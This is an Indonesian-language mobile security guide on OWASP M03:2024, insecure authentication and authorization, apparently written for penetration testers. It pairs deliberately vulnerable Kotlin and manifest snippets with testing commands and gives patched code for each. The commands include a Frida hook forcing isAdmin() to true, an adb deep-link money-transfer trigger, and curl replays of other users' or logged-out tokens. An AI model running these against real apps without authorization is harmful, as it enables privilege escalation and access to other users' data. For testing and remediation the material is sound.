# M03:2024 — Insecure Authentication/Authorization

> Analog langsung ke BAC (Broken Access Control) di dunia web, dengan
> satu perbedaan krusial: di mobile, **attacker bisa menguasai penuh
> environment eksekusi client** (root/jailbreak, Frida, emulator) —
> sehingga setiap authz/authn check yang hanya ditegakkan di client
> dianggap tidak ada sama sekali.

---

## 0. Ringkasan & Taksonomi

| Sub-kelas | Inti Masalah |
|---|---|
| Authentication yang bisa di-bypass secara lokal | Login check cuma di client, server tidak re-validasi session/token |
| Authorization berbasis client-side state | Role/permission disimpan di local storage dan dipercaya tanpa validasi ulang server |
| Session yang tidak expire/tidak di-invalidate | Token lama tetap valid meski user logout atau role berubah |
| Biometric sebagai pengganti otentikasi penuh (bukan pelengkap) | Biometric cuma "unlock app" lokal, tidak terikat ke sesi server yang sebenarnya |
| Insecure Direct Object Reference via API mobile | Endpoint backend yang dipakai app mobile tidak mengecek ownership — sama persis BOLA/IDOR di web (lihat `AGENTS.md` §2.1) |

---

## 1. Konsep & Akar Masalah

### Android & iOS — prinsip sama

Device pengguna (apapun OS-nya) adalah **lingkungan yang tidak
dipercaya (untrusted environment)** dari sudut pandang keamanan server.
Attacker yang memiliki device (atau menjalankan app di emulator yang
mereka kontrol penuh) bisa:
- Membaca & mengubah semua state di memory app runtime (Frida).
- Melewati UI flow yang "seharusnya" wajib dilalui (panggil fungsi
  internal langsung lewat hook, tanpa pernah menyentuh tombol di UI).
- Memodifikasi request sebelum dikirim, termasuk field yang di client
  terlihat "read-only".

Konsekuensinya: **satu-satunya tempat yang sah untuk menegakkan
authentication/authorization adalah server** — persis prinsip yang
sama dengan BAC di web (`AGENTS.md` §4), tapi lebih sering dilanggar
di mobile karena developer menganggap "app sudah terinstal & diverifikasi
Play Store/App Store" sebagai bentuk kepercayaan tambahan, padahal itu
cuma mengecek integritas distribusi, bukan integritas runtime di tangan
pengguna.

### Kasus khusus biometric

Biometric authentication di mobile (Face ID/Touch ID/Android
Biometric) secara desain adalah **lapisan kenyamanan device-local**,
bukan pengganti otentikasi server. Kalau app memperlakukan "biometric
berhasil" sebagai setara dengan "user benar-benar login ke server",
itu kesalahan arsitektur — lihat M01 §2.4 untuk cara hook bypass-nya.

---

## 2. Skenario Eksploitasi Nyata & Contoh Kode Rentan

### 2.1 Role/permission dipercaya dari local storage tanpa validasi server

```kotlin
// VULNERABLE — role disimpan di SharedPreferences, UI percaya penuh
val userRole = sharedPrefs.getString("user_role", "member")
if (userRole == "admin") {
    showAdminPanel() // tombol admin muncul kalau value ini di-tamper jadi "admin"
}
```

Dengan root access atau Objection, attacker cukup ubah value di
SharedPreferences secara langsung:

```bash
objection -g com.example.app explore
# di shell objection:
android sharedprefs list
# edit file prefs langsung via adb shell jika app tidak encrypt preferences-nya
```

Kalau endpoint backend yang dipanggil setelah `showAdminPanel()`
**juga** tidak mengecek role di server (cuma percaya UI sudah
"menyaring"), ini langsung jadi BAC-vertical-privesc penuh.

### 2.2 Endpoint API mobile tanpa ownership check (BOLA/IDOR)

```http
GET /api/v2/mobile/orders/8841 HTTP/1.1
Host: api.target.tld
Authorization: Bearer <token milik user A>

HTTP/1.1 200 OK
{"orderId": 8841, "userId": 40221, "total": 1250000, "items": [...]}
```

Kalau `userId` di response **bukan** userId dari token di
`Authorization`, dan endpoint ini tetap mengembalikan 200 untuk ID
order siapapun (bukan cuma milik token itu) — ini BOLA klasik,
persis metodologi §4.3 poin 1 di `AGENTS.md` (diferensial: minta ID
milik sendiri vs ID milik user lain vs ID yang tidak ada, bandingkan
responsnya).

**Catatan khusus mobile**: API mobile sering **berbeda** dari API web
untuk resource yang sama (lihat `AGENTS.md` §4.1.2 Kelompok 3) — tim
backend kadang hanya menerapkan hardening authz di versi web, lupa
versi mobile-nya.

### 2.3 Session yang tidak di-invalidate setelah logout (AndroidManifest + kode)

```kotlin
// VULNERABLE — logout cuma hapus token dari local storage, tidak
// pernah memberitahu server untuk invalidate refresh token
fun logout() {
    sharedPrefs.edit().remove("access_token").remove("refresh_token").apply()
    navigateToLogin()
    // Tidak ada API call ke POST /api/logout atau /api/revoke-token
}
```

Refresh token lama (kalau sempat dicuri sebelumnya lewat vektor lain —
device yang hilang, backup tidak terenkripsi, dsb) tetap valid dipakai
attacker **selamanya** sampai expire natural, meski user sudah
"logout" di device aslinya.

### 2.4 Deep link yang membawa parameter authz tanpa validasi ulang

```xml
<!-- AndroidManifest.xml — VULNERABLE, deep link langsung ke action sensitif -->
<activity android:name=".TransferMoneyActivity" android:exported="true">
    <intent-filter>
        <action android:name="android.intent.action.VIEW" />
        <category android:name="android.intent.category.DEFAULT" />
        <category android:name="android.intent.category.BROWSABLE" />
        <data android:scheme="myapp" android:host="transfer" />
    </intent-filter>
</activity>
```

```kotlin
// VULNERABLE — deep link myapp://transfer?to=ACC123&amount=500000
// langsung dieksekusi tanpa re-autentikasi/konfirmasi tambahan
override fun onCreate(savedInstanceState: Bundle?) {
    val uri = intent.data
    val toAccount = uri?.getQueryParameter("to")
    val amount = uri?.getQueryParameter("amount")
    executeTransfer(toAccount, amount) // VULNERABLE — dieksekusi langsung
}
```

App lain di device yang sama (atau halaman web yang memicu deep link
ini) bisa memicu transfer tanpa interaksi/konfirmasi user sama sekali
— lihat juga M04 untuk Deep Link injection dari sisi validasi input.

---

## 3. Metodologi Pengujian (OWASP MASTG)

Referensi MASTG: **MASTG-TEST-0017** (Testing Session Management),
**MASTG-TEST-0018** (Testing Biometric Authentication), **MASTG-TEST-0205**
(Testing Deep Links).

### 3.1 Static — cek deklarasi komponen exported & deep link (AndroidManifest)

```bash
apktool d app.apk -o app_decoded
grep -A5 "android:exported=\"true\"" app_decoded/AndroidManifest.xml
grep -B2 -A10 "android.intent.category.BROWSABLE" app_decoded/AndroidManifest.xml
```

### 3.2 Dynamic — fuzz deep link langsung dari ADB (tanpa buka app manual)

```bash
adb shell am start -W -a android.intent.action.VIEW \
  -d "myapp://transfer?to=ACC_ATTACKER&amount=999999" com.example.app
```

Perhatikan apakah action langsung tereksekusi atau app menampilkan
konfirmasi/re-auth sebelum melanjutkan.

### 3.3 Dynamic — uji ulang endpoint API mobile dengan token user lain (BOLA, pakai Burp)

```bash
# 1. Login sebagai User A & User B (dua akun), simpan masing-masing token
# 2. Panggil endpoint yang sama dengan ID resource milik A, token B
curl -s -X GET "https://api.target.tld/v2/mobile/orders/8841" \
  -H "Authorization: Bearer $TOKEN_USER_B"
# Kalau tetap 200 dengan data milik A → confirmed BOLA
```

Jalankan metodologi diferensial lengkap sesuai `AGENTS.md` §4.3 — jangan
cuma cek status code, bandingkan juga response body byte-per-byte.

### 3.4 Dynamic — verifikasi invalidation session setelah logout

```bash
# Simpan token sebelum logout
TOKEN_LAMA="eyJhbGci..."

# Logout dari app (via UI atau trigger fungsi logout lewat Frida)
# Lalu coba pakai token lama yang sama
curl -s -X GET "https://api.target.tld/v2/mobile/profile" \
  -H "Authorization: Bearer $TOKEN_LAMA"
# Kalau masih 200 (bukan 401) → session tidak di-invalidate server-side
```

### 3.5 Dynamic — hook fungsi authz check dengan Frida untuk cari client-side-only gating

```javascript
// hook-role-check.js — cari apakah ada fungsi "isAdmin()" yang dipanggil
// di banyak tempat tapi tidak pernah di-cross-check ke server
Java.perform(function () {
    var Utils = Java.use("com.example.app.util.RoleUtils");
    Utils.isAdmin.implementation = function () {
        var result = this.isAdmin();
        console.log("[*] isAdmin() dipanggil, hasil asli: " + result);
        return true; // paksa selalu true, lihat apakah UI admin langsung terbuka
    };
});
```

Kalau memaksa `isAdmin()` return `true` langsung membuka UI admin **dan**
endpoint backend yang dipanggil dari UI itu juga menerima request tanpa
menolak — confirmed vertical privesc end-to-end (bukan cuma UI
terbuka tanpa data nyata yang bisa diakses).

---

## 4. Mitigasi & Kode Aman

### 4.1 Validasi authz selalu di server, client hanya UI hint

```kotlin
// Patched — UI admin ditampilkan dari hint lokal, TAPI setiap request
// sensitif tetap divalidasi penuh di server terlepas dari state client
if (userRole == "admin") {
    showAdminPanel() // boleh, murni UX
}
// Server-side (pseudo, backend):
// @PreAuthorize("hasRole('ADMIN')") — role diambil ulang dari DB per-request,
// TIDAK dari klaim yang dikirim client
```

### 4.2 Logout yang invalidate session server-side

```kotlin
// Patched
suspend fun logout() {
    try {
        apiService.revokeToken(refreshToken) // beri tahu server, invalidate di DB/Redis
    } finally {
        sharedPrefs.edit().clear().apply()
        navigateToLogin()
    }
}
```

### 4.3 Deep link dengan re-autentikasi untuk aksi sensitif

```kotlin
// Patched — aksi sensitif dari deep link WAJIB konfirmasi/re-auth,
// tidak pernah langsung dieksekusi
override fun onCreate(savedInstanceState: Bundle?) {
    val uri = intent.data
    val toAccount = uri?.getQueryParameter("to")
    val amount = uri?.getQueryParameter("amount")
    // Tampilkan dulu konfirmasi + re-auth (PIN/biometric terikat sesi),
    // baru panggil executeTransfer setelah user approve secara eksplisit
    showConfirmationDialog(toAccount, amount) { confirmed ->
        if (confirmed) requireReauth { executeTransfer(toAccount, amount) }
    }
}
```

### 4.4 Checklist remediasi

| Lapisan | Mitigasi |
|---|---|
| Server | Re-validasi role/permission dari DB setiap request, jangan percaya klaim dari token/local state client |
| Session | Refresh token di-revoke server-side saat logout/ganti password/role berubah |
| Deep link | Aksi sensitif dari deep link selalu minta konfirmasi + re-auth, validasi parameter ketat (lihat M04) |
| API mobile | Audit endpoint mobile-specific terpisah dari web — jangan asumsikan hardening web otomatis berlaku di mobile |
| Biometric | Hanya dipakai sebagai lapisan kenyamanan lokal yang terikat ke `CryptoObject`/Keystore, bukan pengganti validasi sesi server (lihat M01 §4.3) |

---

## Referensi

| Sumber | Fungsi |
|---|---|
| MASTG-TEST-0017, MASTG-TEST-0018, MASTG-TEST-0205 | Test case resmi acuan §3 |
| `AGENTS.md` §4 (BAC 8 sub-kategori) | Metodologi diferensial BOLA/IDOR yang berlaku sama di API mobile |
| [M01-improper-credential-usage.md](M01-improper-credential-usage.md) | Biometric sebagai cryptographic binding, bukan gating UI |
| [M04-insufficient-input-output-validation.md](M04-insufficient-input-output-validation.md) | Validasi parameter deep link/Intent lebih dalam |
